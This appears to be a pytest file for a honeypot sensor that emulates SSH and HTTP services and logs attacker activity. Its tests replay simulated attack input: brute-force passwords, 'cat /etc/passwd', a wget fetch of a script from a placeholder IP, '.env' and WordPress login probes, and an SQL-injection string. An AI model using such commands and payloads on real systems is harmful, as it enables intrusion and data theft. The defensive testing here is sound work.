"""End-to-end tests of the SSH and HTTP honeypots against real clients on localhost."""

import asyncio

import aiohttp
import asyncssh
import pytest

from honeynest_sensor.http import server as http_server
from honeynest_sensor.ssh import server as ssh_server


async def _wait_for(pred, timeout=3.0):
    loop = asyncio.get_running_loop()
    end = loop.time() + timeout
    while loop.time() < end:
        if pred():
            return True
        await asyncio.sleep(0.02)
    return False


async def test_ssh_bruteforce_then_shell(config, reporter):
    acceptor = await ssh_server.run(config, reporter)
    try:
        with pytest.raises(asyncssh.PermissionDenied):
            await asyncssh.connect(
                "127.0.0.1",
                config.ssh_port,
                username="root",
                password="wrong",
                known_hosts=None,
                client_keys=None,
                preferred_auth="password",
            )
        async with asyncssh.connect(
            "127.0.0.1",
            config.ssh_port,
            username="root",
            password="123456",
            known_hosts=None,
            client_keys=None,
            preferred_auth="password",
        ) as conn:
            assert conn.get_extra_info("server_version").startswith("SSH-2.0-OpenSSH_8.9p1")
            result = await conn.run("uname -a; cat /etc/passwd", check=False)
            assert "Linux test-host" in result.stdout
            assert "root:x:0:0" in result.stdout

            proc = await conn.create_process(term_type="xterm")
            proc.stdin.write("id\nwget http://198.51.100.1/x.sh\nexit\n")
            out = await asyncio.wait_for(proc.stdout.read(), timeout=5)
            assert "uid=0(root)" in out and "Welcome to Ubuntu" in out
    finally:
        acceptor.close()
        await acceptor.wait_closed()

    assert await _wait_for(lambda: len(reporter.of_type("ssh.session_end")) >= 2)
    failed = reporter.of_type("ssh.login_failed")
    assert any(e.get("password") == "wrong" for e in failed)
    ok = reporter.of_type("ssh.login_success")
    assert ok and ok[0]["username"] == "root" and ok[0]["password"] == "123456"
    cmds = [e["command"] for e in reporter.of_type("ssh.command")]
    assert "uname -a; cat /etc/passwd" in cmds and "id" in cmds
    wget = next(e for e in reporter.of_type("ssh.command") if "wget" in e["command"])
    assert wget["data"]["urls"] == ["http://198.51.100.1/x.sh"]
    assert all(e["dst_port"] == 22 for e in reporter.events)
    sessions = {e["session_id"] for e in reporter.events}
    assert len(sessions) == 2  # one per TCP connection
    assert reporter.of_type("conn.open")


async def test_ssh_refuses_port_forwarding(config, reporter):
    acceptor = await ssh_server.run(config, reporter)
    try:
        async with asyncssh.connect(
            "127.0.0.1",
            config.ssh_port,
            username="root",
            password="123456",
            known_hosts=None,
            client_keys=None,
            preferred_auth="password",
        ) as conn:
            with pytest.raises(asyncssh.ChannelOpenError):
                await conn.open_connection("example.com", 80)
    finally:
        acceptor.close()
        await acceptor.wait_closed()


async def test_http_honeypot_logs_and_serves_panels(config, reporter):
    runner = await http_server.run(config, reporter)
    base = f"http://127.0.0.1:{config.http_port}"
    try:
        async with aiohttp.ClientSession() as s:
            async with s.get(base + "/wp-login.php", headers={"User-Agent": "sqlmap/1.7"}) as r:
                assert r.status == 200 and r.headers["Server"].startswith("Apache")
                assert 'name="log"' in await r.text()
            async with s.post(
                base + "/wp-login.php", data={"log": "admin", "pwd": "admin123"}
            ) as r:
                assert "Invalid username" in await r.text()
            async with s.get(base + "/.env") as r:
                assert "DB_PASSWORD=" in await r.text()
            async with s.get(base + "/item?id=1%27%20OR%20%271%27=%271") as r:
                assert r.status == 404
            async with s.post(base + "/upload", data=b"x" * 200_000) as r:
                assert r.status in (404, 413)
    finally:
        await runner.cleanup()

    logins = reporter.of_type("http.login_attempt")
    assert logins[0]["username"] == "admin" and logins[0]["password"] == "admin123"
    reqs = reporter.of_type("http.request")
    assert any(e["user_agent"] == "sqlmap/1.7" for e in reqs)
    sqli = next(e for e in reqs if e["http_path"].startswith("/item"))
    assert "sqli" in sqli["data"]["hints"]
    env = next(e for e in reqs if e["http_path"] == "/.env")
    assert "scanner_path" in env["data"]["hints"]
